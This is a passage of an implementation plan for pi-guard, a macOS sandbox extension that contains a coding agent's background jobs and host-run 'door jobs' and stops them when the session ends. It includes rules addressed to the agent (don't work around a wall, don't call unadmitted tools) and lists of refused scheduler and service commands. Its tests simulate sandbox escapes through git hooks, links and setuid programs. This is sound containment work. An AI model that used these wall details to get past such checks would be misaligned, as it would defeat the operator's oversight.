- Produces (`src/box/run.ts`): `finishBox` returns `job?: Job` when the run left processes; `BoxDeps.jobRun?: JobRun`; `export async function checkJobs(deps: BoxDeps): Promise<{ ended: Job[]; walls: Wall[] }>` (D7); a run with a job skips `dropMarker` and `closeWalk` in `cleanup`; `checkJobs` drops them when the job ends.
- Consumes: Task 1 modes through `JobRun` (production: `execFile(<guard-door>, args)` with a clean env).

- [ ] **Step 1: Failing tests:**
  1. `test/box-jobs.test.ts` unit (fake `JobRun`): `parseScan` reads tab lines and ignores malformed ones; `JobTable.update` ends a job whose marker no longer scans, keeps others; ids `j1`, `j2` in order; `viewLines` shows id, command first line (≤ 80 chars), `pid comm` list, start time.
  2. Real (darwin, compiler): `startBox` + `finishBox` of `python3 -m http.server 0 >/dev/null 2>&1 &` returns `job` with a `python3` proc; the result content ends with `pi-guard: this call left a job running in the sandbox: j1 (python3 <pid>). /guard jobs lists it; it stops when the session ends.`; the run marker still exists; the profile file is gone.
  3. A run with no leftover returns no `job` and drops its marker (as `9c73fae`).
  4. `checkJobs` with a live job that wrote a protected name (`.git/hooks/post-checkout`) and a link out of its root after its call: the walk restores the file and removes the link, and returns walls naming both; an added folder answered before the job's run is in its walk's roots.
  5. `checkJobs` after the job exited: the job is ended, its marker folder and walk record are removed.
  6. A job that keeps writing to stdout after its call (`yes &`, and `python3 -m http.server 0 &` with one request sent after the call): run through pi's real `bash` tool (`node_modules/@earendil-works/pi-coding-agent/dist/core/tools/bash.js`, `createBashTool` or its exported executor), not a fake. The call returns and a second boxed call finishes; record in the test whether the job survives its next write after the call (SIGPIPE) and write the observed result into the README "Jobs" section. If it dies, the boundary prompt line and the AGENTS.md text already say to redirect; Task 7 test 1 then uses the redirected form.
- [ ] **Step 2: Run** `bun test test/box-jobs.test.ts test/box-extension.test.ts`. Expected: FAIL.
- [ ] **Step 3: Implement** `src/box/jobs.ts` and the `run.ts` changes. The scan in `finishBox` happens after the walk and before `cleanup`; a scan failure (non-zero code other than 0/3, or a throw) logs `jobScan: "failed"` on the `box-result` entry and treats the run as having no job only if the session marker scan right after is empty; otherwise the job is recorded with the hits it has (fail toward listing).
- [ ] **Step 4: Harness.** `bench/job-harness.ts` scenarios: `daemon-found`, `foreground-none`, `job-ends-itself`, `writes-between-calls`, `other-session-ignored`. `bench/job-scan.ts`: median and p95 of 20 `--scan` calls with 1 and 10 markers.
- [ ] **Step 5: Run** the tests and `bun bench/job-harness.ts`. Expected: PASS, all scenarios `ok`.
- [ ] **Step 6: Commit** `T24 P3.1: job table, scan at each boxed call's end, after-run checks while a job runs (I.job)`.

### Task 6: Session end, owner record, leftovers

**Files:** modify `extensions/guard.ts` (`session_shutdown` `:1154`, `session_start` `:1179`, `finishPendingWalks` call `:617`, `sweepBox` `:1204`), `src/door/sweep.ts` (owner record, `sweepStale`), `src/door/server.ts` (`stop` `:328-332`), `src/box/links.ts` (`finishPendingWalks` `:361`); tests `test/box-extension.test.ts`, `test/door-sweep.test.ts`.

**Interfaces:**
- Produces: owner record `{ pi: number; piStart: string; relay: number }` (`piStart` new; older records without it read as "alive unless the pid is gone", the `9c73fae` behaviour); job record `s/<name>.jobs` = `{ session: string; name: string; owner: { pid: number; start: string }; markers: string; control: string; jobs: Job[]; at: string }`, rewritten after each change of the table; `endJobs(reason: "shutdown" | "switch"): Promise<{ stopped: Job[]; left: JobProc[] }>` in `guard.ts`; `leftovers(): Promise<Leftover[]>` with `Leftover = { name: string; owner: "alive" | "gone"; jobs: Job[]; procs: JobProc[]; stopped: boolean }`; `DoorServer.stop({ keepMarkers: boolean })`; `sweepStale(..., { keep: (name) => boolean })`; `finishPendingWalks(dir, restore, { skip: (w: Walk) => boolean })`.
- Log entries (`V39`, read by `T26`): `{ type: "job", event: "start" | "end" | "stopped" | "left" | "adopted", id, kind, runId, command, pids: number[], at }` and `{ type: "jobs-end", reason, stopped: string[], left: number[], at }`.

- [ ] **Step 1: Failing tests** (`test/box-extension.test.ts` with the fake pi and the real binary):
  1. "session end stops every job and leaves nothing": start `sleep 60 &` and a double-forked daemon in two calls; emit `session_shutdown`; `--scan` with the session marker is empty; the log has two `job`/`stopped` entries and one `jobs-end` with `left: []`; the markers folder and the `.jobs` record are gone.
  2. "a job that ignores SIGTERM is killed after the grace" (`trap '' TERM; sleep 60`).
  3. "reload adopts": `session_shutdown` with `reason: "reload"` leaves the job running and the record; the next `session_start` with the same session id and pid (a new door instance name) lists it as `j1` once and logs `adopted`; `leftovers()` is empty; the old marker still exists after `SWEEP_GRACE_MS` (fake clock in `sweepStale`); a final `session_shutdown` stops the job and removes both names' folders and records.
  4. "a new session in the same pi ends the previous session's jobs" (`session_start` with a new id while the table holds a job and no `session_shutdown` came).
  5. "leftover of a live owner is named, never stopped": a record whose owner is this test process (alive, right start time) and a live boxed sleeper under its marker → `leftovers()` returns `owner: "alive"`, the sleeper still runs, `sweepStale` keeps its places.
  6. "leftover of a gone owner is stopped and named": record with a dead pid (or a live pid with a wrong start time) and a live sleeper → stopped, `stopped: true`, its pending walks finished, then its places swept; a log `job`/`stopped` entry names it.
  7. `test/door-sweep.test.ts`: `DoorServer.stop({ keepMarkers: true })` keeps the markers folder; `sweepStale` keeps a name whose `.jobs` record lists processes; `finishPendingWalks` skips a walk whose `owner` is alive.
  8. Linux / jobs off: `session_shutdown` scans nothing and calls no `guard-door` mode (fake `JobRun` records no call).
- [ ] **Step 2: Run** `bun test test/box-extension.test.ts test/door-sweep.test.ts`. Expected: FAIL.
- [ ] **Step 3: Implement.** Order at `session_shutdown`: `endJobs` → `stopDoors` (with `keepMarkers` when anything is left) → existing steps. Order at `session_start`: adopt (same session, same pid) or `endJobs("switch")` → `leftovers()` → `sweepStale` → `finishPendingWalks` → existing steps. `pendingWalk` writes `owner` from the job record.
- [ ] **Step 4: Run** the tests. Expected: PASS.
- [ ] **Step 5: Commit** `T24 P3.1: jobs end with the session; leftovers named, stopped only when their owner is gone (I.job, V39)`.

### Task 7: Jobs on, route, status line, `/guard jobs`, `/guard stop`, view and prompt

**Files:** modify `extensions/guard.ts` (decide deps, `routeCtx` `:392`, the block at `:2314`, `refreshStatus` `:769-773`, command handler `:2578`, `:2714`), `src/ui.ts` (`statusText` `:1601`), `src/boundary.ts` (`BoundaryInput.jobs`, `buildBoundary` `:186`, `boundaryLines`, `boundaryPrompt`); tests `test/box-extension.test.ts`, `test/ui.test.ts`, `test/boundary.test.ts`.

**Interfaces:**
- Produces: `jobsReady(ctx): boolean` (D3) passed as `jobs: true` to `decide` and as `job` to `RouteInput`; `statusText(c, tainted, t, off, jobs?: { mine: number; leftovers?: string })`; `BoundaryInput.jobs?: readonly string[]`; `jobsPromptLine(on: boolean, why?: string): string`.

- [ ] **Step 1: Failing tests:**
  1. `test/box-extension.test.ts` "jobs on: `python3 -m http.server 8765 &` runs boxed, is listed by `/guard boundary` and `/guard jobs`": the boundary view's jobs section has `j1`; after `session_shutdown` nothing scans.
  2. "jobs off paths keep the aeb7e07 refusal text": no UI, bwrap backend, `/guard off`, box off, doors not ready (no compiler), each → blocked with the `:2314` text; a job call that needs the network (`curl x &`) → blocked with "… it would run outside the sandbox".
  3. "/guard stop j1 stops it; /guard stop of a live owner's leftover is refused with its pid; /guard stop x9 says no such job".
  4. `test/ui.test.ts`: `statusText` with `{ mine: 1 }` contains `jobs 1`; with `leftovers: "1 left by an ended session, stopped"` contains it; with neither, equal to the `9c73fae` output.
  5. "kill -9 case": a record of a gone owner with one live sleeper → after `session_start` the status line text names the leftover (`python3 … stopped`), and `/guard jobs` lists it under leftovers.
  6. `test/boundary.test.ts`: `boundaryPrompt` includes `jobsPromptLine(true)` = `Jobs: a command with &, nohup or setsid runs in the sandbox as a job; it is listed and stopped when the session ends. Redirect its output to a file.` and `jobsPromptLine(false, why)` = `Jobs: off (<why>): commands that leave a process running are refused.`; the view lists door jobs under "outside the box" (empty until P3.2).
- [ ] **Step 2: Run** `bun test test/box-extension.test.ts test/ui.test.ts test/boundary.test.ts`. Expected: FAIL.
- [ ] **Step 3: Implement.** The command description at `:2578` names `jobs` and `stop <id>`.
- [ ] **Step 4: Run** the tests. Expected: PASS.
- [ ] **Step 5: Commit** `T24 P3.1: jobs on in the session, status line, /guard jobs and /guard stop, boundary view and prompt (V34, V36, V38)`.

### Task 8: AGENTS.md text, README, V17 table, live, perf, review (P3.1)

**Files:** create `docs/agents-background-work.md` (in `pi-guard/`); modify `README.md` (Sandbox, new "Jobs", Known limits), `bench/RESULTS.md`.

- [ ] **Step 1: Replacement text** `docs/agents-background-work.md`, the whole section the owner pastes over "## Background work and scheduling" of `~/.pi/agent/AGENTS.md` (Mac and oma share it, so it defers to the session's boundary line):

  ```markdown
  ## Background work and scheduling

  - The session's boundary (in the system prompt) says whether jobs are on. With jobs on, a command with `&`, `nohup` or `setsid` runs in the sandbox as a job: it keeps running after the call, `/guard jobs` lists it, and it stops when the session ends. Redirect its output to a file (`cmd > /tmp/cmd.log 2>&1 &`) and read the file.
  - With jobs off (Linux, `/guard off`, no sandbox), pi-guard refuses any command that leaves a process running. Run it in the foreground with a fitting timeout, or give the operator the exact command to run in their own terminal. Say plainly that pi-guard cannot keep it running here.
  - A job cannot be scheduled for later: `crontab`, `at`, `launchctl`, `systemctl start`, `tmux` and `screen` stay refused. For recurring, deferred or "remind me" work, tell the operator.
  - A program that cannot run in the sandbox (for example `tart run`) asks the operator on a card each time, when the boundary lists door jobs; otherwise give the operator the command.
  - When a result ends with `pi-guard sandbox blocked: …`, run the same command again, or just the part that failed, once. Don't work around the wall another way.
  - Never wait with `sleep N` or a polling loop on a job; read its log file when you need its state.
  - `job_run`, `job_*`, `schedule_prompt` and other extension tools are refused until the operator admits them with `/guard admit`: don't call them.
  ```

  The README "Jobs" section links it and says the owner applies it at install.
- [ ] **Step 2: V17 table** in the PR's last commit body:

| `aeb7e07` behaviour | After P3.1 | Give-up / reason | Check |
|---|---|---|---|
| `cmd &`, `nohup`, `setsid`, `disown`, coproc, process substitution (local): refused | macOS, guard on, box on, doors ready, UI: the foreground verdict, run boxed as a job | give-up 5 | Task 3 test 2, Task 4 jobs-on differential, `JobFormForegroundVerdict` |
| same on Linux, `/guard off`, no UI, box off, no compiler, or a call that needs the host | refused, same text | none | Task 3 test 3, Task 7 test 2, `JobsOffAsBase`, `JobNeverLegacy` |
| lifetime form in a remote script (ssh, ssh door, machine in the task) | refused | none | Task 3 tests 3, 5, `RemoteLifetimeRefused` |
| `crontab`, `at`, `launchctl`, `systemctl`, `brew services`, `tmux`, `screen` starts | refused | none | Task 3 test 1 |
| `job_run` | refused by name | none | `test/admit.test.ts` |
| a boxed foreground program that daemonizes itself: its child survived uncaught | listed as a job, stopped at session end | tightening | Task 5 test 2 |

- [ ] **Step 3: Full suite** `bunx tsc --noEmit && bun test test && BASE_ALL=1 bun test test/decide-base.test.ts` (`MOVED = {}`).
- [ ] **Step 4: Live.** (a) In the scratch clone ask the agent to start `python3 -m http.server 8765 &` twice over two sessions: once bare (the roadmap's form) and once with output to a file. Each time run `/guard boundary` and `/guard jobs`, and from an outside terminal `curl -s -o /dev/null -w '%{http_code}' localhost:8765`. Pass: both list `j1`, curl prints `200`, and a second curl after one more agent call still prints `200` (the job survived its writes); `pg | jq -s '[.[]|select(.type=="job" and .event=="start")]|length'` is 1; `/quit`; `pgrep -f 'http.server 8765'` prints nothing; `pg` has `jobs-end` with `left: []`. (b) Same start, then `kill -9 <pi pid>` from another pane; start pi again in the same folder. Pass: the status line names the leftover; `pgrep -f 'http.server 8765'` prints nothing after it says "stopped". (c) `sleep 5 &` under `/guard off`: refused with the `aeb7e07` text. Fallback: `bun bench/job-harness.ts`, recorded as the evidence.
- [ ] **Step 5: Perf** vs Task 0: `bun bench/job-scan.ts` median ≤ 100 ms with 10 markers; boxed `true` per call with no job ≤ base + 30 ms (proposed; this is the scan every call pays); with one job running ≤ base + 150 ms (proposed). Write the numbers in `bench/RESULTS.md` and the commit.
- [ ] **Step 6: Outside review (Codex)**, focus list of P3.1; fix and commit. Last commit names `(P3.1)`.

---

## P3.2 Door jobs

Depends on P3.1 and step 2's plain door (P2.3). Lands `I.job` (door job), `V23` (T24). Removes the hard refusal of a long job that cannot run in the box (give-up 5), always behind a card. Review focus (Gemini): the card every time; setuid / self-sandboxing refused before start; re-check right before spawn; each door job's own control; door jobs never flagged by a session scan and vice versa; no door job from a job whose call ended; `tart run` refused unless the probe passed.

### Task 9: The `tart run` probe (owner-run) and its switch

**Files:** create `bench/tart-job-probe.ts`; `src/door/job.ts` gets `export const TART_RUN_JOB = false` (provisional, OQ10).

- [ ] **Step 1: Write the probe.** Builds a door-job profile (D10) in a scratch dir, runs `sandbox-exec -f <profile> tart run mac_jr --no-graphics` detached, waits up to 120 s for `tart ip mac_jr`, then: `guard-door --scan <control> <marker>` (prints flagged pids with `comm`), `ps -axo pid,ppid,comm` filtered for `Virtualization` and `tart`; `guard-door --stop 5000 <control> <marker>`; then waits up to 30 s for `tart list` to show `mac_jr` stopped and no `Virtualization` VM process. Prints `PASS` only when the VM process was among the flagged pids and everything stopped; else `FAIL: <which>`, and stops the VM with `tart stop mac_jr` either way.
- [ ] **Step 2: Unit check** `bun test test/door-job.test.ts -t "tart probe parses"` over recorded output fixtures (`test/fixtures/jobs/tart-pass.txt`, `tart-fail.txt`, written by hand from the probe's format).
- [ ] **Step 3: Owner-run.** Record "owner-run, not run" unless the owner runs `bun bench/tart-job-probe.ts` on this Mac with `mac_jr`. On `PASS`, a one-line commit flips `TART_RUN_JOB = true` with the probe output in the body.
- [ ] **Step 4: Commit** `T24 P3.2: tart run probe (owner-run) and its switch, off until it passes (I.job open item)`.

### Task 10: Door-job verdict and profile

**Files:** create `src/door/job.ts`; modify `src/door/verdict.ts` (export the facts it computes), `src/box/jobs.ts` (`Job.kind` `"door"`); tests new `test/door-job.test.ts`.

**Interfaces:**
- Produces (`src/door/job.ts`):
  ```ts
  export interface ProgramFacts { real: string; dev: number; ino: number; size: number; mtimeMs: number; mode: number; sha256: string; appSandbox: boolean | "unknown" }
  export interface DoorJobFacts { door: DoorFacts /* step 2 */; program: ProgramFacts; setid: boolean; selfSandbox: boolean; tartRun: boolean; jobsReady: boolean; hasUI: boolean; inFlight: boolean }
  export type DoorJobVerdict = { kind: "refuse"; why: string } | { kind: "card" };
  export function doorJobFromFacts(f: DoorJobFacts): DoorJobVerdict;
  export function programFacts(real: string): Promise<ProgramFacts>; // stat + sha256 + codesign
  export function sameProgram(a: ProgramFacts, b: ProgramFacts): boolean;
  export function doorJobProfile(control: string, mark: string): string;
  ```
- `doorJobFromFacts` refuses (in this order, each with a `V38` reason naming it): not in flight / not a member; any plain-door refusal of `doorVerdict`; `setid`; `selfSandbox` (real path `/usr/bin/sandbox-exec`, or `appSandbox !== false`); `tartRun && !TART_RUN_JOB` (text: "tart run cannot run as a job yet: its VM may start outside the job (owner probe pending); run it in your own terminal"); `!jobsReady`; `!hasUI`. Otherwise `card`. Never `run`: no answer in scope exists for a door job.

- [ ] **Step 1: Failing tests** `test/door-job.test.ts`:
  1. A setuid fixture (copy of a small binary with mode 4755 in a temp dir; skip with reason if `chmod` cannot set it) and `/bin/ps` (real path) → refused, reason names setuid; `/usr/bin/sandbox-exec` → refused; a binary whose `codesign` entitlements include `com.apple.security.app-sandbox` (fixture: `test/fixtures/jobs/appsandbox.xml` fed to the parser) → refused; codesign error → `"unknown"` → refused.
  2. `tart run mac_jr` with `TART_RUN_JOB = false` → refused with the text above; `tart list` is not a door job case (plain door).
  3. Every plain-door refusal case of `test/door-plain.test.ts` (shell, interpreter, box-writable program, relative path arg, guard or never path arg, service start, over budget) → refused as a door job too (table-driven from the same fixtures).
  4. A plain fixture program (`test/fixtures/jobs/forker.c`, compiled in `beforeAll`; double-forks, setsid, sleeps 60) → `card`; a secret-marked session → `card` (never `run`).
  5. `sameProgram` is false when any of real path, ino, size, mtime, mode, sha256, entitlements differ.
  6. `doorJobProfile` text: allow default, one deny on the literal control with the mark; real `sandbox-exec`: under it `/bin/ps` fails (exit 126), a nested `sandbox-exec` exits 71, writing the control fails, writing elsewhere works (prototype 2 rerun as a test).
  7. Scan separation (real): a door-job daemon and a session-box daemon running together; the door-job scan (`.dj-1` marker + its control) flags only the first; the session scan only the second; two door jobs with separate controls are told apart.
  8. "tart probe parses" (Task 9 fixtures).
- [ ] **Step 2: Run** `bun test test/door-job.test.ts`. Expected: FAIL.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run.** Expected: PASS. `bunx tsc --noEmit`.
- [ ] **Step 5: Commit** `T24 P3.2: door-job verdict, program facts and the allow-all profile (I.job, V23, V40)`.

### Task 11: Door jobs at the door server

**Files:** modify `door/guard-door.c` (client flag `--job`, frame field `job: true`), `src/door/server.ts` (`handle`, the call-end kill `:100-114`, `:341`), `src/ui.ts` (door-job card model), `extensions/guard.ts` (start, table, record, session end, view), `src/boundary.ts` (door jobs under "outside the box"); tests `test/door-job.test.ts`, `test/door-relay.test.ts`, `test/box-extension.test.ts`, `bench/door-harness.ts`.

**Interfaces:**
- Consumes: `doorJobFromFacts`, `programFacts`, `sameProgram`, `doorJobProfile` (Task 10); `doorJobDir`, `jobLogOf` (Task 1); `JobTable`, `stopJobs`, `scanJobs` (Task 5); `endJobs`, `leftovers` (Task 6).
- Produces: card kind `"door-job"` with one answer `Once` (and `No`); `wall-card` log entry with that kind; `job` log entries with `kind: "door"`; the client prints `pi-guard: door job d1 started (pid <n>); output: <log>. /guard jobs lists it; it stops when the session ends.` and exits 0.

- [ ] **Step 1: Failing tests:**
  1. `test/door-relay.test.ts`: `guard-door --job prog a b` sends `{ argv: ["prog","a","b"], job: true }`; without `--job` no `job` field.
  2. `test/door-job.test.ts` (server with scripted card): a `card` verdict shows the door-job card (exact argv, "runs outside the sandbox until the session ends, with no wall but its own control file; pi-guard can stop it", no session or keep option); Once → spawned under the profile, `Job` with `kind: "door"`, `d1`; No → refused, `V38` line; card timeout → waiting (exit 75), nothing spawned.
  3. Re-check before spawn: replace the program file between card and answer (same path, new content) → refused "the program changed while the card was open"; same for mode bits gaining setuid.
  4. The call ends right after start: the door job keeps running (not killed by the call-end kill); a plain door call in the same run is still killed.
  5. A door call (job or plain) from a job whose call ended → refused "run not in flight" (step 2 behaviour kept), with the `V38` text naming `/guard jobs`.
  6. Runtime fallback: a fixture that runs `sandbox-exec` itself as a door job (its real path passes the static checks) exits 71 → the next `tool_result` tells the agent "cannot run under the allow-all profile; refused as a job", the job is closed, log `job`/`end` with `why`.
  7. `test/box-extension.test.ts`: `session_shutdown` stops door jobs with their own controls; a leftover door job of a gone owner is stopped at the next start; `/guard boundary` lists `d1` under "outside the box"; `/guard keep` never lists a door job.
- [ ] **Step 2: Run** `bun test test/door-job.test.ts test/door-relay.test.ts test/box-extension.test.ts`. Expected: FAIL.
- [ ] **Step 3: Implement.** Spawn: `/usr/bin/sandbox-exec -f <dj dir>/profile.sb <real> <args>` with `detached: true`, `stdio: ["ignore", log, log]`, env and cwd of the plain door (step 2 D8), `unref()`. Create the marker and control files before spawn. Record the job and rewrite the `.jobs` record before the client is answered.
- [ ] **Step 4: Harness** adds `door-job-once`, `door-job-setuid-refused`, `door-job-ends-with-session` to `bench/door-harness.ts`. Run it and the tests. Expected: PASS.
- [ ] **Step 5: Commit** `T24 P3.2: door jobs start after a card, run under the allow-all profile, stop with the session (I.job, V23, V36)`.

### Task 12: Proof duty, V17 table, live, perf, review (P3.2)

**Files:** `proofs/Decide.dfy`, `test/dafny/model.ts`, `proofs/README.md`, `test/props.test.ts`, `test/z3.test.ts` (only if it encodes door facts; else note "no Z3 model of doors" as in step 2).

- [ ] **Step 1: Dafny** (Decide 70 → 72): `datatype DoorJobFacts` mirroring `doorJobFromFacts`'s inputs (with step 2's `DoorFacts`), `function DoorJobOf`, lemmas `DoorJobAlwaysAsks` (the result is never a run: `Card` or `Refuse`, whatever answers exist; `I.keep` "door job: once, keep no") and `DoorJobRefusedSetid` (`setid || selfSandbox || (tartRun && !tartOk)` ⇒ `Refuse`). `test/dafny/model.ts` compares `doorJobFromFacts` with `DoorJobOf` on generated facts. oma recipe; Decide 72, 0 errors.
- [ ] **Step 2: props:** "door job: no generated fact set gives a run; any plain-door refusal is a door-job refusal" (≥ 200 runs).
- [ ] **Step 3: V17 table** in the last commit body:

| `aeb7e07` behaviour | After P3.2 | Give-up / reason | Check |
|---|---|---|---|
| a long host program (`some-daemon &`): refused; as a plain door call (step 2): killed at the call's end | `guard-door --job`: card every time, then runs under the allow-all profile, listed, stopped at session end | give-up 5 | Task 11 tests 2, 4; `DoorJobAlwaysAsks` |
| setuid or self-sandboxing program as a door job | refused before start | none (new path) | Task 10 test 1, `DoorJobRefusedSetid` |
| `tart run` | refused unless the owner probe passed | none until then | Task 10 test 2 |

- [ ] **Step 4: Full suite** as Task 8 step 3.
- [ ] **Step 5: Live.** (a) Fixture: ask the agent to run `guard-door --job <worktree>/pi-guard/test/fixtures/jobs/forker` (built by the test setup into a non-box-writable dir). Pass: one card (`pg | jq -s '[.[]|select(.type=="wall-card")|.cards[]|select(.kind=="door-job")]|length'` = 1), `/guard jobs` lists `d1`, after `/quit` `pgrep -f forker` prints nothing. (b) **owner-run**, VM: `tart run mac_jr --net-bridged=en0` as a door job (only if `TART_RUN_JOB` is true): one card, the VM boots, `tart ip mac_jr` answers, at session end the VM stops and the scan is empty. With the switch off: refused with the text of Task 10, no card. Fallback: `bun bench/door-harness.ts`.
- [ ] **Step 6: Perf:** `bun bench/job-scan.ts` with one door job + one box job: total scan time ≤ 100 ms.
- [ ] **Step 7: Outside review (Gemini)**, P3.2 focus; fix and commit. Last commit names `(P3.2)`.

---

### Task 13: Step gate

On `feat/pi-guard-boundary-step3`, after Task 12. Do not flip `T24`: the owner does that with the spec skill.

| Change | Check |
|---|---|
| Scan, stop, alive (P3.1) | Task 1 tests, harness `daemon-found`, `other-session-ignored` |
| Session marker in every run | Task 2 tests (marker cannot be removed from the box) |
| Lifetime split, jobs opt-in, route | Tasks 3-4, `RemoteLifetimeRefused`, `JobsOffAsBase`, `JobFormForegroundVerdict`, `JobNeverLegacy`, jobs-on differential |
| Table, checks while a job runs | Task 5 tests, harness `writes-between-calls` |
| Session end, leftovers | Task 6 tests |
| Status line, commands, view, prompt | Task 7 tests |
| Door jobs (P3.2) | Tasks 10-11 tests, `DoorJobAlwaysAsks`, `DoorJobRefusedSetid` |

- [ ] **Step 1: Stub scan.** `/opt/homebrew/bin/git diff 9c73fae -U0 -- src extensions bench test proofs door docs ':!test/fixtures' | /opt/homebrew/bin/rg '^\+.*(TODO|TBD|FIXME|test\.(skip|only)\(|it\.skip|describe\.skip)'`. Expected: no output. `TART_RUN_JOB = false` is a named switch, not a stub; list it in the hand-off.
- [ ] **Step 2: Full suite and V17.** `bunx tsc --noEmit && bun test test && BASE_ALL=1 bun test test/decide-base.test.ts`. Expected: exit 0, `MOVED = {}`, jobs-on differential green, pass count = Task 0 base + tests added.
- [ ] **Step 3: Dafny on oma.** Glob 13, Rules 19, Decide 72 (or the counts the tasks recorded), 0 errors; `test/dafny.test.ts` passes; `proofs/README.md` matches.
- [ ] **Step 4: Shadow report.** `bun bench/shadow-report.ts --from 2026-12-16 | tail -3` prints `looser: 0`; `bun bench/boundary-replay.ts "$HOME/.pi/agent/sessions" | tail -1` exits 0; `git status --short bench/results` shows nothing new outside `private/`.
- [ ] **Step 5: Harnesses.** `bun bench/job-harness.ts` and `bun bench/door-harness.ts` all ok; `bun bench/job-scan.ts` ≤ 100 ms.
- [ ] **Step 6: Live** results of Tasks 8 and 12 recorded; `pgrep -f 'http.server 8765|forker'` prints nothing at the end.
- [ ] **Step 7: README.** "Jobs" (box jobs, door jobs, `/guard jobs`, `/guard stop`, leftovers, the AGENTS.md text and that the owner applies it), Known limits from `§C` that hold from `T24`: the write gap while a job runs; a process a host service starts (`launchctl`, `open -a`) is out of reach; a door job can remove its own marker; refused writes of a job after its call are not walls. Commit `T24: README for step 3, jobs (I.job, V36)`.
- [ ] **Step 8: Hand-off note** in the last commit body: commit shas, test and Dafny counts, perf against base, live results and fallbacks, owner-run items not run (`tart` probe, VM live), the OQs below with the answers the code took.

---

## Open questions (with the answer this plan follows)

All **provisional**: the plan follows the answer; the owner may overrule at merge.

1. **Where the session marker lives and who may write it.** `<markers>/.job/probe`, allowed (`file-write-data` only) by every boxed run of the session, read-only runs included. A box process can write bytes into it (harmless) but cannot remove or replace it (Task 2 test 3).
2. **Owner liveness.** pid + start time from the kernel, and unsandboxed, recorded in `DOOR_HOME` (never written by the box). Older owner records without a start time keep the `9c73fae` pid-only rule.
3. **Reload and session switch.** Reload (`reason: "reload"`): jobs keep running and are adopted by the same session in the same pi. `/new`, resume, fork in the same pi: the previous session's jobs end. Task 0 step 5 fills the observed table: _(filled by Task 0)_.
4. **No UI.** Lifetime forms stay refused (`V17` give-ups are interactive only).
5. **Service starts.** `setsid`, `disown`, `daemonize` (process stays in the box) become jobs; `crontab`, `at`, `batch`, `launchctl`, `systemctl`, `systemd-run`, `loginctl`, `brew services`, `git maintenance start`, `start-stop-daemon`, `tmux`, `screen` stay refused (they hand work to a service outside the box, or start a terminal server). `tmux`/`screen` in the box could be measured later.
6. **Command names.** `/guard jobs` (list) and `/guard stop <id>` (one job). No `stop all`.
7. **Leftovers of a gone owner.** Stopped automatically at the next session start, and named in its status line and `/guard jobs` ("stopped"). A leftover of a live session is named and never stopped from another session.
8. **"After every call".** Every `tool_result` of any tool runs the scan and each live job's walk. A job's refused writes after its call are not read from the kernel log (no card can follow them); `T26`'s report may add them.
9. **How a door job starts.** Explicitly, `guard-door --job <program> <args>` from the box. A plain door call stays killed at its call's end; its `V38` text names `--job`.
10. **`tart run`.** Refused as a job until the owner's probe (Task 9) passes on `mac_jr`; then one commit flips `TART_RUN_JOB`.
11. **Door calls from a job.** Refused once the job's call has ended (run not in flight; step 2 D1). A dev server that needs a door program must get it in the foreground.
12. **Scan cost on every call.** About 20 ms per boxed call (prototype); gate base + 30 ms with no job (proposed). If it fails, scan only after calls whose parse has a lifetime form and at each `tool_result` while a job runs, and say in the README that a self-daemonizing program is found at the next scan of a lifetime call or at session end.

## Spec conflicts found while planning

- **"The person can stop any listed job at any time" vs "stopped only when the session that owned them is gone"** (`I.job`). A leftover of another live session is listed but cannot be stopped from here. This plan takes the second (OQ7).
- **`serviceKind` start in the box** (`SPEC-decidable.md` Decisions, 2026-12-17 note): "a job when its process stays in the box, else a wall that is never granted". A `launchctl submit` from the box may succeed outside it with no wall. This plan refuses every hand-off start before the run (OQ5): stricter than the note, the same as `aeb7e07`.
- **AGENTS.md is shared by the Mac and oma** (`SPEC-decidable.md` Known limits), but jobs are macOS-only until `T27`. The replacement text defers to the session's boundary line instead of saying jobs work.
- **Scan after every call** is how the `SPEC-decidable` Known limit "self-daemonizing foreground program … closed on macOS at `T24`" closes, but the spec gives no cost bound for it. OQ12 sets a proposed one.
- **Roadmap P3.2 "Depends on P2.3"**: met (step 2 merged into `feat/pi-guard-redesign` `5b4454c`). Roadmap branch `feat/pi-guard-record` no longer exists (Override 1).
